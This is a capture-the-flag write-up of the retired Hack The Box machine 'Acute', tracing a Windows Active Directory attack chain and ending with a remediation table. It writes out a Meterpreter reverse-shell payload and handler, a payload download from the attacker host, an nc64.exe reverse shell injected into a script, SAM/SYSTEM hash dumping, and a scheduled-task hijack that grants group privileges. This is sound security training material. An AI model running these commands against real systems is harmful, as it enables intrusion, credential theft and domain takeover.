# HackTheBox — Acute

**Platform:** Hack The Box
**Difficulty:** Hard
**OS:** Windows (Active Directory)
**Target IP:** 10.10.11.145 *(HTB-assigned, changes per instance)*
**Domain:** `acute.local`
**Hostname:** `atsserver.acute.local`
**Skills:** OSINT/metadata harvesting, document metadata analysis, PowerShell Web Access (PSWA) abuse, default-password spraying, Meterpreter screen capture for credential theft, Just Enough Administration (JEA) constrained endpoint abuse, scheduled-task hijacking, SAM/SYSTEM hive extraction, offline hash cracking, Active Directory group-privilege abuse

> This box is **retired** on HTB, so this writeup is safe to publish per HTB's content policy. Flag values and credentials have been redacted below — only the method is shown.

## Summary

Acute is a hard-rated Windows Active Directory machine with an unusually long attack chain. A single web application leaks staff names and a document whose metadata provides both a default password and a target computer name needed to authenticate to a **PowerShell Web Access** portal. From there, a web shell is upgraded to a full Meterpreter session, and literally *watching the screen* of the logged-in user via screen captures reveals a second set of credentials being used in a script. Those credentials unlock a heavily restricted **JEA (Just Enough Administration)** PowerShell endpoint on the domain controller, which — despite being locked down to a small allow-list of commands — can still be abused to modify a script executed by another, higher-privileged user on a separate machine, pivoting again. From there, local SAM/SYSTEM hive extraction yields a crackable Administrator hash, and that account's access is finally leveraged to hijack a scheduled batch file (run by the one user authorized to manage a privileged AD group) to add an attacker-controlled account to that group — escalating all the way to effective Domain Admin.

## Enumeration

### Nmap

Only a single port was found open:

```
443/tcp open  ssl/http  Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
```

The SSL certificate's Subject/SAN fields disclosed two hostnames: **`atsserver.acute.local`** and **`acute.local`**. Both were added to `/etc/hosts`.

### Web Enumeration

`acute.local` returned nothing useful. `atsserver.acute.local`, however, hosted a company onboarding/staff site. Browsing it revealed several staff names, which were converted to the apparent AD username convention (first-initial + surname):

```
Aileen Wallace  -> awallace
Charlotte Hall  -> chall
Evan Davies     -> edavies
Ieuan Monks     -> imonks
Joshua Morgan   -> jmorgan
Lois Hopkins    -> lhopkins
```

The "About" page linked to a document, `New_Starter_CheckList_v7.docx`. Downloading and reviewing it revealed:

- A default password issued to new starters: **`Password1!`**
- A link to a remote access portal: `https://atsserver.acute.local/Acute_Staff_Access` — a **Windows PowerShell Web Access (PSWA)** logon page.
- A note stating that Group Membership changes are restricted to a specific user, "Lois," who alone is authorized to manage the **site admin** group — a detail that becomes critical much later in the chain.

Checking the document's **metadata** revealed the computer name it was authored on: `Acute-PC01`. PSWA requires not just a username/password but also a target **computer name** to connect to, so this was a necessary missing piece.

## Initial Access

### PowerShell Web Access Login

Testing combinations of the harvested usernames, the default password, and the computer name `Acute-PC01` against the PSWA portal (observing subtle differences in error messages to narrow down valid combinations) eventually succeeded with:

```
Username:      edavies
Password:      Password1!
Computer name: Acute-PC01
```

This logged into a web-based PowerShell console running **as `edavies` on `Acute-PC01`**.

### Upgrading to Meterpreter

The PSWA console interface is cumbersome for interactive work, so a Meterpreter payload was generated and staged:

```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<attacker-ip> LPORT=4444 -f exe > rev.exe
python3 -m http.server 1234
```

A Metasploit handler was started to catch the callback:

```
use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_tcp
set LHOST <attacker-ip>
set LPORT 4444
run
```

Direct downloads to the current directory from the PSWA shell failed (likely blocked by Windows Defender), so the payload was instead downloaded into `C:\Utils`:

```powershell
wget http://<attacker-ip>:1234/rev.exe -outfile r.exe
```

Executing it returned a full Meterpreter session as `edavies`. A standard shell and PowerShell session were spawned from within Meterpreter for easier follow-up commands.

### Credential Theft via Screen Capture

Enumeration (including WinPEAS) revealed an active RDP session on the box. Rather than attempting to hijack that session directly, Meterpreter's built-in **`screenshare`** (live screen capture) functionality was used repeatedly to passively observe what the logged-in user (`edavies`) was doing.

This paid off: screenshots captured `edavies` constructing a PowerShell credential object and connecting to **`atsserver`** (the domain controller) as **`acute\imonks`**, with the plaintext password visible on-screen:

```
imonks : [REDACTED]
```

## Lateral Movement — `edavies` → `imonks` on ATSSERVER

### Discovering a JEA Constrained Endpoint

Attempting to replicate `edavies`'s actions, a credential object was built for `imonks`:

```powershell
$pass = ConvertTo-SecureString "[REDACTED]" -AsPlainText -Force
$cred = New-Object System.Management.Automation.PSCredential("ACUTE\imonks", $pass)
```

Direct remote commands failed until the correct **session configuration name** was supplied — `imonks` is restricted to a custom **JEA (Just Enough Administration)** endpoint named `dc_manage`, which limits the account to a specific allow-listed set of cmdlets rather than full PowerShell access:

```powershell
Invoke-Command -ScriptBlock { whoami } -ComputerName ATSSERVER -ConfigurationName dc_manage -Credential $cred
```

This succeeded, confirming remote command execution (within JEA's constraints) as `imonks` on the domain controller. `user.txt` was retrieved the same way:

```powershell
Invoke-Command -ScriptBlock { cat C:\users\imonks\desktop\user.txt } -ComputerName ATSSERVER -ConfigurationName dc_manage -Credential $cred
```

### Enumerating the JEA Allow-List

```powershell
Invoke-Command -ScriptBlock { Get-Command } -ComputerName ATSSERVER -ConfigurationName dc_manage -Credential $cred
```

This revealed a useful (if limited) set of allowed cmdlets, including file read/write primitives (`Get-Content`/`cat`, `Set-Content`/`sc`). Browsing `Program Files` revealed an unusual directory, `keepmeon`, inaccessible to `imonks` directly — a detail that becomes relevant again later. `imonks`'s desktop also contained a PowerShell script, `wm.ps1`, which embedded hardcoded credentials for `jmorgan` used to connect to `Acute-PC01`. Checking group membership confirmed `jmorgan` was a **local Administrator on Acute-PC01**.

### Pivoting to `jmorgan` via Script Hijacking

Although `imonks` couldn't directly use `jmorgan`'s credentials interactively, the JEA allow-list's file-write capability (`Set-Content`) could be used to **modify `wm.ps1` itself** — a script that `jmorgan`, as local admin on `Acute-PC01`, apparently executes. A copy of the earlier `nc64.exe` reverse shell binary was uploaded to `C:\Utils` on the target via the same download-to-disk approach as before, and the script was rewritten to launch it:

```powershell
Invoke-Command -ScriptBlock {
  ((cat ..\desktop\wm.ps1 -Raw) -replace 'Get-Volume', 'C:\utils\nc64.exe -e cmd <attacker-ip> 443')
    | sc -Path ..\desktop\wm.ps1
} -ComputerName ATSSERVER -ConfigurationName dc_manage -Credential $cred
```

With a listener running (`rlwrap -cAr nc -lnvp 443`), the script was triggered to run:

```powershell
Invoke-Command -ScriptBlock { C:\users\imonks\desktop\wm.ps1 } -ComputerName ATSSERVER -ConfigurationName dc_manage -Credential $cred
```

This returned a shell as **`jmorgan`** — a local administrator on `Acute-PC01`.

## Privilege Escalation — Local Admin to Domain Admin

### Dumping Local Hashes

As a local administrator, `jmorgan` was able to back up the SAM and SYSTEM registry hives:

```cmd
reg save HKLM\sam sam.bak
reg save HKLM\system sys.bak
```

These files were pulled back through the original Meterpreter session (`download sam.bak`, `download sys.bak`) and processed offline with Impacket:

```bash
secretsdump.py -sam sam.bak -system sys.bak LOCAL
```

This recovered local NTLM hashes, including the local Administrator's. Cracking it with Hashcat against `rockyou.txt` recovered the plaintext:

```
Administrator : [REDACTED]
```

### From Local Admin to Site Admin to Domain Admin

Using this cracked password for a *different* domain account, **`awallace`** (coincidentally sharing the same password, a sign of broad password reuse in the environment), a new JEA session was authenticated on `ATSSERVER`. This account had read access to the previously inaccessible `keepmeon` directory, revealing a `.bat` file that runs **every 5 minutes**, described as being "for Lois's use only."

Recalling the onboarding document's note that **Lois** is the sole account authorized to manage the **`site_admin`** group, and that `site_admin` in turn has rights over the **Domain Admins** group, the attack path became clear: since the scheduled `.bat` file runs as Lois, and the JEA allow-list permits writing files, a malicious script could be dropped into the watched location to execute **as Lois** on its next 5-minute run:

```powershell
Invoke-Command -ScriptBlock {
  Set-Content -Path '\program files\keepmeon\0xdf.bat' -Value 'net group site_admin awallace /add /domain'
} -ComputerName ATSSERVER -ConfigurationName dc_manage -Credential $cred
```

After waiting for the scheduled task to fire, group membership was confirmed:

```powershell
Invoke-Command -ScriptBlock { net group Site_Admin /domain } -ComputerName ATSSERVER -ConfigurationName dc_manage -Credential $cred
```

`awallace` was now a member of `site_admin` — a group with rights over **Domain Admins** — granting effective domain administrator access. `root.txt` was retrieved:

```powershell
Invoke-Command -ScriptBlock { cat \users\administrator\desktop\root.txt } -ComputerName ATSSERVER -ConfigurationName dc_manage -Credential $cred
```

confirming full domain compromise.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Sensitive info in a public document & its metadata | A staff onboarding document disclosed a default password and leaked an internal computer name via file metadata | Scrub metadata from documents before publishing; never store default/shared passwords in distributable documents |
| Default password reuse | New-hire accounts retained a shared default password (`Password1!`) | Enforce mandatory password change on first login; never allow org-wide default passwords to persist |
| PowerShell Web Access exposed externally | PSWA portal reachable without additional network restriction, enabling credential spraying | Restrict PSWA to internal networks or VPN; enforce MFA and account lockout policies on the portal |
| Screen-capture credential theft | A user's on-screen activity (building a PSCredential object with a visible plaintext password) leaked credentials to anyone with GUI/screen access to their session | Avoid typing plaintext secrets into interactive sessions where screen capture/monitoring could be possible; use `Get-Credential` prompts or secure vaults instead of inline plaintext strings |
| JEA endpoint allowed script modification | The `dc_manage` JEA endpoint's allow-listed commands (file read/write) were sufficient to tamper with a script executed by a different, more privileged account | Scope JEA role capabilities as tightly as possible; avoid allowing write access to paths/scripts executed by other, more privileged accounts from within a constrained endpoint |
| Local Administrator password reused across accounts | The cracked local Administrator password was also valid for a separate domain account (`awallace`) | Enforce unique passwords across all local and domain accounts; never reuse local admin credentials elsewhere |
| Scheduled task hijacking (`keepmeon.bat`) | A scheduled script run as a highly privileged user (with rights to manage `site_admin`) was writable by a lower-privileged account | Apply strict ACLs on any file executed by a scheduled task or privileged account; never allow lower-privileged accounts write access to code paths executed by more privileged ones |
| Nested group privilege chain (`site_admin` → `Domain Admins`) | A seemingly minor custom group had indirect rights over Domain Admins | Regularly audit nested group memberships and effective permissions; avoid granting any group transitive control over Domain Admins without strict oversight |

## Tools Used

- `nmap` — port/service scanning
- Web browser — staff site and document enumeration
- Document metadata tools (e.g. `exiftool`) — recovering the authoring computer name
- Windows PowerShell Web Access (PSWA) — initial authenticated access
- `msfvenom` / Metasploit (`multi/handler`) — Meterpreter payload generation and handling
- Meterpreter `screenshare` — passive credential theft via screen capture
- `Invoke-Command` (JEA / `dc_manage` endpoint) — constrained remote execution and script tampering
- `nc64.exe` — reverse shell payload for lateral movement
- `reg save` + Impacket `secretsdump.py` — SAM/SYSTEM hive extraction and hash dumping
- Hashcat — offline password cracking
- Native AD tools (`net group`, `net localgroup`) — group enumeration and privilege escalation
